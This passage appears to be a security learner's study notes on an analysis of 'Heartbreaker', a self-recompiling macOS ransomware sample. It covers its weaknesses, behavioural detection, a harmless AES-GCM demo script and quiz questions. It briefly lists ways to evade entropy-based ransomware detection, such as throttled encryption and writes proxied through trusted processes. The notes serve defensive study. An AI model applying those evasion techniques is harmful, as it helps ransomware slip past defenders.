>     *   *False Positives:* Legitimate software (like backup tools or archive utilities) also writes dense, encrypted streams, making process trust and user exceptions vital.
>     *   *Bypass Vectors:* An attacker could slow down encryption speed to slip under time-based thresholds, abuse trusted child processes to proxy the writes, or target files too small for reliable entropy classification. 
> *   **The silver lining of evasion:** For you as a SaaS/AWS and macOS practitioner, remember that forcing attackers to adopt these evasion techniques (throttling speed, adding complexity, or changing process trees) introduces operational friction, slower attack execution, and alternative telemetry artifacts that can be caught by layered controls and robust offline backups.

### Takeaways

Heartbreaker is unlikely to pose a major real-world threat in its current form. It only targets files under ~/Downloads , lacks awareness of macOS privacy protections, embeds a universal recovery key, depends on a now-unavailable build framework, and performs an exceptionally noisy Rust installation and compilation workflow. Its disabled “Decrypt Files” button does not actually recover anything, either.

As a research specimen, however, it is pretty interesting (wellll, at least to me!).

First, Heartbreaker demonstrates an unusual approach to metamorphism on macOS. Rather than decrypting or rewriting its machine code in memory, it carries its own Rust source, transforms that source, invokes the native build toolchain, and attempts to replace itself with the result. Because each generation embeds its newly transformed source, the design can—in principle—continue across executions.

Second, it illustrates the limitations of relying on hashes and overly brittle static signatures. A successful rebuild changes the bytes of the Mach-O, and therefore its cryptographic hash, without meaningfully changing what the program does. Detection strategies that depend solely on one known sample will always struggle with this kind of mutation.

Third, it also illustrates the limits of metamorphism. Heartbreaker can rename variables, generate junk functions, shuffle source, and produce a different binary, but none of that changes the behavior required to achieve its objective. It must still open user files, overwrite them with encrypted data, rename them, establish persistence, and display its ransom demand. Those actions remain visible to Endpoint Security and other behavioral monitoring systems.

Finally, Heartbreaker validates the central premise behind RansomWhere?: ransomware families, implementations, and binary identities may change, but the fundamental impact behavior remains remarkably stable. By focusing on the rapid creation or modification of encrypted files by an untrusted process, defenders can detect previously unknown ransomware without first requiring a sample-specific signature.

Of course, this doesn’t mean signatures are useless, nor that a single heuristic can stop every attack. As always, the best defense is a layered one.

Still, Heartbreaker can rewrite its source, rebuild its binary, and change its hash—but to ransom a Mac, it ultimately has to encrypt the user’s files. And that’s where we catch it.

If you’re into macOS security research like this, I’d love to invite you to “ Objective by the Sea ,” our Apple security conference. The talks have been announced and tickets are now on sale! Best of all, it’s in Hawaii! 🌴

Objective by the Sea (#OBTS) v9

> **Plain-English Walkthrough:**
>
> - **Low Operational Threat:** Despite its interesting mechanics, Heartbreaker is a weak real-world adversary. It is scoped exclusively to `~/Downloads`, has no mechanism to bypass macOS privacy controls (Transparency, Consent, and Control), hardcodes its recovery key, and relies on an offline or deprecated build environment. 
> - **The Self-Rebuilding Metamorphic Loop:** Instead of packing, obfuscating, or mutating compiled machine code in memory, Heartbreaker uses high-level source-to-source mutation. It modifies its own embedded Rust source code, invokes the local compiler toolchain to build a new [Mach-O Binary Format](https://developer.apple.com/library/archive/documentation/DeveloperTools/Conceptual/MachOTopics/0-Introduction/introduction.html#//apple), and tries to swap itself out with the freshly compiled binary. 
> - **The Failure of Static Signatures:** Because every generation recompiles from mutated source code, the binary's byte sequence—and therefore its cryptographic hash—changes completely. This highlights why simple static file hashes fail against self-rebuilding or polymorphic malware.
> - **Why Behavioral Defenses Win:** Metamorphism changes variable names, shuffles code structure, and scrambles hashes, but it cannot change the program's ultimate functional requirements. To execute a ransomware attack, the binary *must* still open files, write encrypted bytes, and drop ransom notes. 
> - **Visibility via Native APIs:** Those core actions expose the process to security tools monitoring system events via the [Apple Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity.md). As long as detection logic focuses on invariant malicious actions (like rapid, unauthorized file mass-modification) rather than file hashes, these variants are caught regardless of how many times they recompile themselves.

---

## 2. Primitive Transfer Bridge
- **macOS:** Transitioning from inspecting static Mach-O file hashes to tracking runtime file-system mutation streams via the Endpoint Security framework.
- **AWS / IAM / Cloud:** Shifting reliance from static IAM policy credential fingerprints to continuous behavioral anomaly detection for anomalous data exfiltration or mass resource encryption.
- **SaaS / Enterprise Apps:** Moving away from blocklisting known malicious file extensions to monitoring bulk API calls that rapidly alter or export sensitive documents.

## 3. Safe Personal-Mac Lab (5–10 Min)
```bash
cat << 'EOF' > /tmp/lab_demo.py
import os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

# Simulate file encryption behavior matching Heartbreaker's primitive
key = AESGCM.generate_key(bit_length=256)
aesgcm = AESGCM(key)
nonce = os.urandom(12)

original_data = b"Confidential enterprise configuration data."
ciphertext = aesgcm.encrypt(nonce, original_data, None)

# Verify round-trip decryption
recovered = aesgcm.decrypt(nonce, ciphertext, None)
assert recovered == original_data
print("SUCCESS: AES-GCM round-trip verification passed.")
EOF
python3 -m pip install cryptography >/dev/null 2>&1
python3 /tmp/lab_demo.py
rm -rf /tmp/lab_demo.py
```

## 4. Blind Recall Check
* **60-Second Look Back:**
1. Why does Heartbreaker's metamorphic rebuilding process fail to evade behavioral detection tools like RansomWhere??
     <details><summary>Reveal Answer</summary>Heartbreaker must still execute the fundamental operational behavior required to achieve its objective—opening user files, overwriting them with encrypted data, and renaming them—which triggers behavioral anomaly heuristics regardless of how much its binary hash and internal source code mutate.</details>
  2. How is the original Rust source code recovered from compiled Heartbreaker binaries without relying on complex decompilation?
     <details><summary>Reveal Answer</summary>The malware deliberately utilizes Rust's <code>include_str!</code> macro at build time to store the raw source code of <code>main.rs</code> and <code>build.rs</code> directly inside the Mach-O binary as data.</details>
* **Today's 2 Questions:** Two cause-and-effect mechanism questions (NO trivia), each with `<details><summary>Reveal Answer</summary>...</details>`.
1. Why does embedding a static AES-GCM symmetric key directly inside the compiled ransomware binary permit immediate file recovery for victims?
     <details><summary>Reveal Answer</summary>Because AES-GCM is symmetric and the key is hardcoded into the binary strings along with the unencrypted nonce stored inside each encrypted file header, an analyst can extract the exact key and run a trivial decryptor script without breaking any cryptographic protections.</details>
  2. What is the operational side effect of Heartbreaker's metamorphic strategy that exposes its execution to local security auditing?
     <details><summary>Reveal Answer</summary>Because Heartbreaker relies on invoking the native Rust build toolchain (Cargo) to recompile its embedded source code on disk, it generates an exceptionally noisy process creation and compilation workflow that easily flags monitoring agents.</details>

---
## 5. Verified Sources & Further Reading
- **Apple Endpoint Security Framework** — [https://developer.apple.com/documentation/endpointsecurity.md](https://developer.apple.com/documentation/endpointsecurity.md)
- **Mach-O Binary Format** — [Introduction](https://developer.apple.com/library/archive/documentation/DeveloperTools/Conceptual/MachOTopics/0-Introduction/introduction.html#//apple)
- **AES-GCM Authenticated Encryption** — [aes_gcm - Rust](https://docs.rs/aes-gcm/%5E0.10.3)
